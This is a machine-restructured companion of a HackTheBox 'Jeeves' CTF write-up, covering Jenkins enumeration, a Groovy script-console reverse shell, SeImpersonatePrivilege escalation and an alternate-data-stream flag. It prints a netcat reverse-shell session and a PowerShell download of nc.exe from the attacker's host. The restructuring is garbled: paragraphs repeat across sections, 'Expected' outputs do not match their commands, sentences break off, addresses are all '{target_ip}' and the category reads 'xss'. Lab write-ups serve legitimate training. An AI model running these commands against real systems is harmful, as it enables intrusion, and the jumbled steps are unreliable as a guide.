# Jeeves

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8337EA509C84B9D0`
> Repository: siunam321/CTF-Writeups
> Original path: HackTheBox/Jeeves/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HackTheBox/Jeeves/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this HackTheBox Jeeves machine, you'll learn: Exploiting Jenkins, privilege escalation via SeImpersonatePrivilege, and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this HackTheBox Jeeves machine, you'll learn: Exploiting Jenkins, privilege escalation via SeImpersonatePrivilege, and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Jeeves and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Service Enumeration
- HTTP on Port 80
- HTTP on Port 50000
- Initial Foothold

## Tools

gobuster, netcat, python, file, git

## Phases

### enumeration: Service Enumeration

As usual, scan the machine for open ports via rustscan! Rustscan: According to rustscan result, we have 4 ports are opened:

**Expected:** ┌[siunam♥earth]-(~/ctf/htb/Machines/Jeeves)-[2023.05.26|15:25:13(HKT)]
└> export RHOSTS={target_ip}           
┌[siunam♥earth]-(~/ctf/htb/Machines/Jeeves)-[2023.05.26|15:25:15(HKT)]
└> rustscan --ulimit 5000 -b 4500 -t 2000 --range 1-65535 $RHOSTS -- -sC -sV -oN rustscan/rustscan.txt
[...]
PORT      STATE SERVICE      REASON  VERSION
80/tcp    open  http         syn-ack Microsoft IIS httpd 10.0
|_http-title: Ask Jeeves
|_http-server-header: Microsoft-IIS/10.0
| http-methods: 
|   Supported Methods: OPTIONS TRACE GET HEAD POST
|_  Potentially risky methods: TRACE
135/tcp   open  msrpc        syn-ack Microsoft Windows RPC
445/tcp   open  microsoft-ds syn-ack Microsoft Windows 7 - 10 microsoft-ds (workgroup: WORKGROUP)
50000/tcp open  http         syn-ack Jetty 9.4.z-SNAPSHOT
|_http-server-header: Jetty(9.4.z-SNAPSHOT)
|_http-title: Error 404 Not Found
Service Info: Host: JEEVES; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb-security-mode: 
|   account_used: guest

### analysis: HTTP on Port 80

Adding a new host to /etc/hosts: Home page: As you can see, it's the "Ask Jeeves" search engine. Ask Jeeves, now known as Ask.com, was a question-and-answer and search engine business that was founded in 1996 by David Warthen and Garrett Gruener. (From https://fourweekmba.com/what-happened-to-ask-jeeves/) When we search something: It outputs an error. However, it's just a static image: Nothing useful... I also enumerated hidden directory and file via gobuster, but no luck.

```bash
┌[siunam♥earth]-(~/ctf/htb/Machines/Jeeves)-[2023.05.26|15:26:34(HKT)]
└> echo "$RHOSTS jeeves.htb" | sudo tee -a /etc/hosts
```

**Expected:** outputs an error.

### analysis: HTTP on Port 50000

Home page: According to our rustscan's output, this web application is using Jetty: Jetty provides a web server and servlet container, additionally providing support for HTTP/2, WebSocket, OSGi, JMX, JNDI, JAAS and many other integrations. These components are open source and are freely available for commercial use and distribution. (From https://www.eclipse.org/jetty/) We can see it's version is: 9.4.z-SNAPSHOT Then, I tried to use searchsploit to find public exploit for that version: However,

```bash
┌[siunam♥earth]-(~/ctf/htb/Machines/Jeeves)-[2023.05.26|16:01:27(HKT)]
└> searchsploit Jetty
------------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                           |  Path
------------------------------------------------------------------------- ---------------------------------
Eclipse Jetty 11.0.5 - Sensitive File Disclosure                         | java/webapps/50478.txt
Jetty 3.1.6/3.1.7/4.1 Servlet Engine - Arbitrary Command Execution       | cgi/webapps/21895.txt
Jetty 4.1 Servlet Engine - Cross-Site Scripting                          | jsp/webapps/21875.txt
Jetty 6.1.x - JSP Snoop Page Multiple Cross-Site Scripting Vulnerabiliti | jsp/webapps/33564.txt
jetty 6.x < 7.x - Cross-Site Scripting / Information Disclosure / Inject | jsp/webapps/9887.txt
Jetty 9.4.37.v20210219 - Information Disclosure                          | java/webapps/50438.txt
Jetty Web Server - Directory Traversal                                   | windows/remote/36318.txt
Mortbay Jetty 7.0.0-pre5 Dispatcher Servlet - Denial of Service          | multiple/dos/8646.php
------------------------------------------------------------------------- ---------------------------------
```

**Expected:** 50000/tcp open  http         syn-ack Jetty 9.4.z-SNAPSHOT
|_http-server-header: Jetty(9.4.z-SNAPSHOT)
|_http-title: Error 404 Not Found
...
┌[siunam♥earth]-(~/ctf/htb/Machines/Jeeves)-[2023.05.26|15:52:58(HKT)]
└> gobuster dir -w /usr/share/seclists/Discovery/Web-Content/raft-large-words.txt -u http://jeeves.htb:50000/ -t 40 -x jsp,jspf,jspx,xsp 
[...]
/askjeeves            (Status: 302) [Size: 0] [--> http://jeeves.htb:50000/askjeeves/]

### exploitation: Initial Foothold

We can Google "Jenkins reverse shell", and you should found this blog. In that blog, we can go to "Manage Jenkins" -> "Script Console" to use the Groovy Script console. This console allows a user to run commands for automation and reporting using a groovy script. Let's get a reverse shell! Generate a Groovy reverse shell: (From revshells.com) Setup a nc listener: Run the payload: I'm user kohsuke in host jeeves! user.txt:

```bash
┌[siunam♥earth]-(~/ctf/htb/Machines/Jeeves)-[2023.05.26|16:11:24(HKT)]
└> rlwrap -cAr nc -lnvp 443
listening on [any] 443 ...
```

**Expected:** C:\Users\Administrator\.jenkins>cd c:\users\kohsuke\desktop
cd c:\users\kohsuke\desktop

c:\Users\kohsuke\Desktop>type user.txt
type user.txt
{Redacted}
c:\Users\kohsuke\Desktop>ipconfig
ipconfig

Windows IP Configuration

Ethernet adapter Ethernet0:

   Connection-specific DNS Suffix  . : 
   IPv4 Address. . . . . . . . . . . : {target_ip}
   Subnet Mask . . . . . . . . . . . : {target_ip}
   Default Gateway . . . . . . . . . : {target_ip}

Tunnel adapter isatap.{4079B648-26D5-4A56-9108-2A55EC5CE6CA}:

   Media State . . . . . . . . . . . : Media disconnected
   Connection-specific DNS Suffix  . :

### exploitation: Initial Foothold (command 2)

We can Google "Jenkins reverse shell", and you should found this blog. In that blog, we can go to "Manage Jenkins" -> "Script Console" to use the Groovy Script console. This console allows a user to run commands for automation and reporting using a groovy script. Let's get a reverse shell! Generate a Groovy reverse shell: (From revshells.com) Setup a nc listener: Run the payload: I'm user kohsuke in host jeeves! user.txt:

```bash
┌[siunam♥earth]-(~/ctf/htb/Machines/Jeeves)-[2023.05.26|16:11:24(HKT)]
└> rlwrap -cAr nc -lnvp 443
listening on [any] 443 ...
connect to [{target_ip}] from (UNKNOWN) [{target_ip}] 49677
Microsoft Windows [Version 10.0.10586]
(c) 2015 Microsoft Corporation. All rights reserved.

C:\Users\Administrator\.jenkins>whoami && ipconfig /all
whoami && ipconfig /all
jeeves\kohsuke

Windows IP Configuration

   Host Name . . . . . . . . . . . . : Jeeves
   Primary Dns Suffix  . . . . . . . :
   Node Type . . . . . . . . . . . . : Hybrid
   IP Routing Enabled. . . . . . . . : No
   WINS Proxy Enabled. . . . . . . . : No

Ethernet adapter Ethernet0:

   Connection-specific DNS Suffix  . :
   Description . . . . . . . . . . . : Intel(R) 82574L Gigabit Network Connection
   Physical Address. . . . . . . . . : 00-50-56-B9-03-3A
   DHCP Enabled. . . . . . . . . . . : No
   Autoconfiguration Enabled . . . . : Yes
   IPv4 Address. . . . . . . . . . . : {target_ip}(Preferred)
   Subnet Mask . . . . . . . . . . . : {target_ip}
   Default Gateway . . . . . . . . . : {target_ip}
   DNS Servers . . . . . . . . . . . : {target_ip}
   NetBIOS over Tcpip. . . . . . . . : Enabled

Tunnel adapter isatap.{4079B648-26D5-4A56-9108-2A55EC5CE6CA}:

   Media State . . . . . . . . . . . : Media disconnected
   Connection-specific DNS Suffix  . :
   Description . . . . . . . . . . . : Microsoft ISATAP Adapter #3
   Physical Address. . . . . . . . . : 00-00-00-00-00-00-00-E0
   DHCP Enabled. . . . . . . . . . . : No
   Autoconfiguration Enabled . . . . : Yes
```

**Expected:** C:\Users\Administrator\.jenkins>cd c:\users\kohsuke\desktop
cd c:\users\kohsuke\desktop

c:\Users\kohsuke\Desktop>type user.txt
type user.txt
{Redacted}
c:\Users\kohsuke\Desktop>ipconfig
ipconfig

Windows IP Configuration

Ethernet adapter Ethernet0:

   Connection-specific DNS Suffix  . : 
   IPv4 Address. . . . . . . . . . . : {target_ip}
   Subnet Mask . . . . . . . . . . . : {target_ip}
   Default Gateway . . . . . . . . . : {target_ip}

Tunnel adapter isatap.{4079B648-26D5-4A56-9108-2A55EC5CE6CA}:

   Media State . . . . . . . . . . . : Media disconnected
   Connection-specific DNS Suffix  . :

### analysis: `jeeves/kohsuke` to `NT AUTHORITY\SYSTEM`

Let's enumerate! systeminfo: This machine is x64 Windows 10 Pro 10.0.10586 N/A Build 10586. Check local user: Only 1 local user: kohsuke. This user is inside the Users group. Extract patchs and updates: It's kinda old, maybe we can do Kernel Exploit? Check kohsuke user permission: Oh! We found something interesting! The SeImpersonatePrivilege is enabled!! That being said, we can use some potatoes.exe to escalate our privilege to NT AUTHORITY\SYSTEM!! Since the machine's Windows 10 build version

```bash
c:\Users\kohsuke\Desktop>net user
net user

User accounts for \\JEEVES

-------------------------------------------------------------------------------
Administrator            DefaultAccount           Guest
kohsuke
```

**Expected:** c:\Users\kohsuke\Desktop>systeminfo
systeminfo

Host Name:                 JEEVES
OS Name:                   Microsoft Windows 10 Pro
OS Version:                10.0.10586 N/A Build 10586
[...]
System Type:               x64-based PC
[...]
...
c:\Users\kohsuke\Desktop>net user kohsuke
net user kohsuke
User name                    kohsuke
[...]
Local Group Memberships      *Users
...
c:\Users\kohsuke\Desktop>powershell iwr -Uri http://{target_ip}/nc.exe -OutFile nc.exe

c:\Users\kohsuke\Desktop>.\nc.exe -h
[v1.10 NT]
connect to somewhere:	nc [-options] hostname port[s] [ports] ... 
listen for inbound:	nc -l -p port [options] [hostname] [port]
options:
	-d		detach from console, stealth mode

	-e prog		inbound program to exec [dangerous!!]
	-g gateway	source-routing hop point[s], up to 8
	-G num		source-routing pointer: 4, 8, 12, ...
	-h		this cruft
	-i secs		delay interval for lines sent, ports scanned
	-l		listen mode, for inbound connects
	-L		listen harder, re-listen on socket close
	-n		numeric-only IP addresses, no DNS
	-o file		hex dump of traffic
	-p port		local port number
	-r		randomize local and remote ports
	-s addr		local source address
	-t		answer TELNET negotiation
	-u

### analysis: `jeeves/kohsuke` to `NT AUTHORITY\SYSTEM` (command 2)

Let's enumerate! systeminfo: This machine is x64 Windows 10 Pro 10.0.10586 N/A Build 10586. Check local user: Only 1 local user: kohsuke. This user is inside the Users group. Extract patchs and updates: It's kinda old, maybe we can do Kernel Exploit? Check kohsuke user permission: Oh! We found something interesting! The SeImpersonatePrivilege is enabled!! That being said, we can use some potatoes.exe to escalate our privilege to NT AUTHORITY\SYSTEM!! Since the machine's Windows 10 build version

```bash
c:\Users\kohsuke\Desktop>wmic qfe
wmic qfe
Caption                                     CSName  Description      FixComments  HotFixID   InstallDate  InstalledBy          InstalledOn  Name  ServicePackInEffect  Status
http://support.microsoft.com/?kbid=3150513  JEEVES  Update                        KB3150513               NT AUTHORITY\SYSTEM  10/26/2017
http://support.microsoft.com/?kbid=3161102  JEEVES  Update                        KB3161102               NT AUTHORITY\SYSTEM  10/25/2017
http://support.microsoft.com/?kbid=3172729  JEEVES  Security Update               KB3172729               NT AUTHORITY\SYSTEM  10/25/2017
http://support.microsoft.com/?kbid=3173428  JEEVES  Update                        KB3173428               NT AUTHORITY\SYSTEM  10/25/2017
http://support.microsoft.com/?kbid=4021702  JEEVES  Update                        KB4021702               NT AUTHORITY\SYSTEM  10/26/2017
http://support.microsoft.com/?kbid=4022633  JEEVES  Update                        KB4022633               NT AUTHORITY\SYSTEM  10/25/2017
http://support.microsoft.com/?kbid=4033631  JEEVES  Update                        KB4033631               NT AUTHORITY\SYSTEM  10/26/2017
http://support.microsoft.com/?kbid=4035632  JEEVES  Update                        KB4035632               NT AUTHORITY\SYSTEM  10/25/2017
http://support.microsoft.com/?kbid=4051613  JEEVES  Update                        KB4051613               NT AUTHORITY\SYSTEM  11/4/2017
http://support.microsoft.com/?kbid=4041689  JEEVES  Security Update               KB4041689               NT AUTHORITY\SYSTEM  10/26/2017
```

**Expected:** c:\Users\kohsuke\Desktop>systeminfo
systeminfo

Host Name:                 JEEVES
OS Name:                   Microsoft Windows 10 Pro
OS Version:                10.0.10586 N/A Build 10586
[...]
System Type:               x64-based PC
[...]
...
c:\Users\kohsuke\Desktop>net user kohsuke
net user kohsuke
User name                    kohsuke
[...]
Local Group Memberships      *Users
...
c:\Users\kohsuke\Desktop>powershell iwr -Uri http://{target_ip}/nc.exe -OutFile nc.exe

c:\Users\kohsuke\Desktop>.\nc.exe -h
[v1.10 NT]
connect to somewhere:	nc [-options] hostname port[s] [ports] ... 
listen for inbound:	nc -l -p port [options] [hostname] [port]
options:
	-d		detach from console, stealth mode

	-e prog		inbound program to exec [dangerous!!]
	-g gateway	source-routing hop point[s], up to 8
	-G num		source-routing pointer: 4, 8, 12, ...
	-h		this cruft
	-i secs		delay interval for lines sent, ports scanned
	-l		listen mode, for inbound connects
	-L		listen harder, re-listen on socket close
	-n		numeric-only IP addresses, no DNS
	-o file		hex dump of traffic
	-p port		local port number
	-r		randomize local and remote ports
	-s addr		local source address
	-t		answer TELNET negotiation
	-u

### analysis: `jeeves/kohsuke` to `NT AUTHORITY\SYSTEM` (command 3)

Let's enumerate! systeminfo: This machine is x64 Windows 10 Pro 10.0.10586 N/A Build 10586. Check local user: Only 1 local user: kohsuke. This user is inside the Users group. Extract patchs and updates: It's kinda old, maybe we can do Kernel Exploit? Check kohsuke user permission: Oh! We found something interesting! The SeImpersonatePrivilege is enabled!! That being said, we can use some potatoes.exe to escalate our privilege to NT AUTHORITY\SYSTEM!! Since the machine's Windows 10 build version

```bash
c:\Users\kohsuke\Desktop>whoami /all
whoami /all

USER INFORMATION
----------------

User Name      SID
============== ===========================================
jeeves\kohsuke S-1-5-21-2851396806-8246019-2289784878-1001

GROUP INFORMATION
-----------------

Group Name                           Type             SID          Attributes
==================================== ================ ============ ==================================================
Everyone                             Well-known group S-1-1-0      Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                        Alias            S-1-5-32-545 Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\SERVICE                 Well-known group S-1-5-6      Mandatory group, Enabled by default, Enabled group
CONSOLE LOGON                        Well-known group S-1-2-1      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users     Well-known group S-1-5-11     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization       Well-known group S-1-5-15     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Local account           Well-known group S-1-5-113    Mandatory group, Enabled by default, Enabled group
LOCAL                                Well-known group S-1-2-0      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NTLM Authentication     Well-known group S-1-5-64-10  Mandatory group, Enabled by default, Enabled group
Mandatory Label\High Mandatory Level Label            S-1-16-12288

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                               State
============================= ========================================= ========
SeShutdownPrivilege           Shut down the system                      Disabled
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled
SeUndockPrivilege             Remove computer from docking station      Disabled
SeImpersonatePrivilege        Impersonate a client after authentication Enabled
SeCreateGlobalPrivilege       Create global objects                     Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set            Disabled
SeTimeZonePrivilege           Change the time zone                      Disabled
```

**Expected:** c:\Users\kohsuke\Desktop>systeminfo
systeminfo

Host Name:                 JEEVES
OS Name:                   Microsoft Windows 10 Pro
OS Version:                10.0.10586 N/A Build 10586
[...]
System Type:               x64-based PC
[...]
...
c:\Users\kohsuke\Desktop>net user kohsuke
net user kohsuke
User name                    kohsuke
[...]
Local Group Memberships      *Users
...
c:\Users\kohsuke\Desktop>powershell iwr -Uri http://{target_ip}/nc.exe -OutFile nc.exe

c:\Users\kohsuke\Desktop>.\nc.exe -h
[v1.10 NT]
connect to somewhere:	nc [-options] hostname port[s] [ports] ... 
listen for inbound:	nc -l -p port [options] [hostname] [port]
options:
	-d		detach from console, stealth mode

	-e prog		inbound program to exec [dangerous!!]
	-g gateway	source-routing hop point[s], up to 8
	-G num		source-routing pointer: 4, 8, 12, ...
	-h		this cruft
	-i secs		delay interval for lines sent, ports scanned
	-l		listen mode, for inbound connects
	-L		listen harder, re-listen on socket close
	-n		numeric-only IP addresses, no DNS
	-o file		hex dump of traffic
	-p port		local port number
	-r		randomize local and remote ports
	-s addr		local source address
	-t		answer TELNET negotiation
	-u

### analysis: Rooted

In user Administrator's Desktop directory, we see this: In here, we can use /r option in dir to display Alternate Data Streams (ADS) of the file: Alternate Data Streams (ADS) are a file attribute only found on the NTFS file system.aspx). In this system a file is built up from a couple of attributes, one of them is $Data, aka the data attribute. Looking at the regular data stream of a text file there is no mystery. It simply contains the text inside the text file. But that is only the primary dat

```bash
C:\Windows\system32>type c:\users\administrator\desktop\hm.txt
type c:\users\administrator\desktop\hm.txt
The flag is elsewhere.  Look deeper.
```

**Expected:** c:\Users\Administrator\Desktop>more < hm.txt:root.txt:$DATA
{Redacted}

### analysis: Rooted (command 2)

In user Administrator's Desktop directory, we see this: In here, we can use /r option in dir to display Alternate Data Streams (ADS) of the file: Alternate Data Streams (ADS) are a file attribute only found on the NTFS file system.aspx). In this system a file is built up from a couple of attributes, one of them is $Data, aka the data attribute. Looking at the regular data stream of a text file there is no mystery. It simply contains the text inside the text file. But that is only the primary dat

```bash
C:\Windows\system32> cd c:\Users\administrator\desktop
c:\Users\Administrator\Desktop>dir /r
 Volume in drive C has no label.
 Volume Serial Number is 71A1-6FA1

 Directory of c:\Users\Administrator\Desktop

11/08/2017  10:05 AM              .
11/08/2017  10:05 AM              ..
12/24/2017  03:51 AM                36 hm.txt
                                    34 hm.txt:root.txt:$DATA
11/08/2017  10:05 AM               797 Windows 10 Update Assistant.lnk
```

**Expected:** c:\Users\Administrator\Desktop>more < hm.txt:root.txt:$DATA
{Redacted}

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `HackTheBox/Jeeves/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HackTheBox/Jeeves/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
